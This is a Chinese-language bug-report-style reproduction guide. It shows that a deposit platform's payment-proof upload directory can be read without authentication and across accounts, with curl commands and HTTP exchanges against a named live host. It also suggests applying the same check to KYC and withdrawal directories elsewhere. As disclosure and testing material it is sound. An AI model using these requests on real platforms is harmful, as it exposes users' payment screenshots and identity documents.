# 充值付款凭证静态目录 /uploads/deposits/ 零鉴权（匿名 + 跨用户可读）

## 一句话
manual_proof 充值流程的上传接口把付款凭证写成
`https://<api>/uploads/deposits/<13位毫秒时间戳>-<16位hex>.<ext>`，
该静态目录没有挂任何鉴权：匿名（无 Cookie / Authorization）与任意其它账号的会话
都能 HTTP 200 取回原图字节。

## 前置条件
- 一个可自助注册的平台账号（**仅用于产生一次上传动作**；读取侧完全不需要账号）
- 目标提供人工审核型充值通道：`POST /api/wallet/deposit/`（multipart，含 `proof` 文件）

## 复现步骤

### 0) 定位上传入口
前端充值页 / JS bundle 里搜 `wallet/deposit`、`proof`、`manual_proof`、`channelId`。
留意路径尾斜杠：`POST /api/wallet/deposit/` 与无尾斜杠可能是不同路由 / 不同中间件分支。

### 1) 账号 A 上传凭证，取得服务端生成的文件名
```http
POST /api/wallet/deposit/ HTTP/1.1
Host: api.kyyl.top
Authorization: Bearer <A_JWT>
Content-Type: multipart/form-data; boundary=----B

------B
Content-Disposition: form-data; name="amount"

12.34
------B
Content-Disposition: form-data; name="channel"

usdt:1
------B
Content-Disposition: form-data; name="channelId"

1
------B
Content-Disposition: form-data; name="proof"; filename="proof.png"
Content-Type: image/png

<PNG bytes>
------B--
```
```
HTTP/2 201
{"success":true,"data":{"id":"1876","orderNo":"DMW94IA6HF5DA97","userId":"19960",
 "proofImageUrl":"/uploads/deposits/1794220411911-0ddf6beacbada1d0.png",
 "status":"pending","source":"manual_proof"}}
```
文件名字形：`<13 位 Unix 毫秒时间戳>-<16 位小写 hex>.<按 magic 推断的扩展名>`

### 2) 匿名读取（核心判据）
```bash
curl -sS --noproxy '*' -o got.bin \
  -w '%{http_code} %{size_download} %{content_type}\n' \
  "https://api.kyyl.top/uploads/deposits/1794220411911-0ddf6beacbada1d0.png"
# 不带任何 Cookie / Authorization
```
期望：`200 <len> image/png`，且 `xxd got.bin` 与上传源文件逐字节一致。
响应头典型：`server: nginx` / `content-type: image/png` /
`x-content-type-options: nosniff` / `cache-control: public, max-age=604800`

### 3) 跨账号读取（证明没有属主校验）
账号 B 再上传一份 → 得到 `/uploads/deposits/1794221090011-34b49968788663d0.png`（属主 uid 19962）。
分别用「匿名」和「账号 A 的 Authorization」请求该 URL → 两者均 `200 image/png`。
**只有「匿名可读」+「跨属主可读」同时成立，才能排除"该文件本来就是公开素材"。**

### 4) 阴性对照（证明是静态目录单独漏挂，而非全局鉴权失效）
```bash
curl -sS --noproxy '*' -w '\n[%{http_code}]\n' https://api.kyyl.top/api/wallet/deposits
# → 401 {"code":"UNAUTHORIZED","message":"Missing session"}

curl -sS --noproxy '*' -w '\n[%{http_code} %{size_download}]\n' https://api.kyyl.top/uploads/
curl -sS --noproxy '*' -w '\n[%{http_code} %{size_download}]\n' https://api.kyyl.top/uploads/deposits/
# → 404（nginx，目录列举关闭）
```

## 判据表
| 观察 | 结论 |
|---|---|
| 匿名 GET 具体文件 → 200 且字节与上传一致 | 静态目录无鉴权 |
| 他人文件用自己的会话读 → 200 | 无属主校验，构成 IDOR / 越权访问 |
| 无 token 打业务接口 → 401 | 鉴权中间件是活的，缺陷仅限静态目录 |
| 目录 URL → 404 | 不可列举，批量遍历风险不成立（如实降级） |

## 常见失败原因 / 排除假阴性
1. **只请求目录拿到 404 就判"不存在"** —— 目录列举关闭 ≠ 文件取不到，必须拿到具体文件名再打。
2. **试图枚举文件名**：16 位 hex = 2^64，别写遍历脚本。本条性质是「URL 一旦外泄即永久公开」，
   不是批量遍历型泄露，报告里要这么写，别夸大。
3. **只测自己的文件** —— 不构成漏洞。必须跨属主（别人上传的文件名）或完全匿名，二者至少一个成立。
4. **API 域 vs 主站域**：上传接口与静态目录都在 api 子域；打主站 SPA 路径会吃到 index.html 的假 200，
   判定要看 `content-type` 和实际字节，不要只看状态码。
5. **CDN / 中间缓存**：响应带 `cache-control: public, max-age=604800`，修好之后旧 URL 仍可能从缓存取回；
   复验修复要加 cache-buster 或直打源站 IP。
6. **带 Cookie 反而 401/403** 的情况（个别网关对静态路径也走鉴权分支）：此时用完全匿名再试一次，
   两种态都要记录，否则会漏判。

## 影响与边界（诚实标注）
- 泄露物 = 用户上传的真实转账/付款截图（可能含姓名、卡号、金额）。
  按业务设计只有本人与后台审核员可见。
- 未取得后台审核权限，也未因此获得入账能力；**不构成入金闭环**，属访问控制缺失 / 信息暴露。
- 定级 medium：利用门槛在「能否拿到 URL」，而 URL 主要经截图分享、客服转交、日志 / Referer 外泄。

## 通用化（同类手动审核入金平台）
见到响应里回显 `proofImageUrl` / `attachmentUrl` / `voucher` / `uploadPath` 这类路径字段，
就把该路径去掉 Cookie 直接 GET 一次：`200 + 原字节` 即命中。
同一手法可平移到 KYC 证件照目录、提现凭证目录、聊天附件目录。

## 备注
原始报文里的响应字段 `source` 曾被上游管道污染成 `soucommand execution validation`，
语义即 `"source": "manual_proof"`。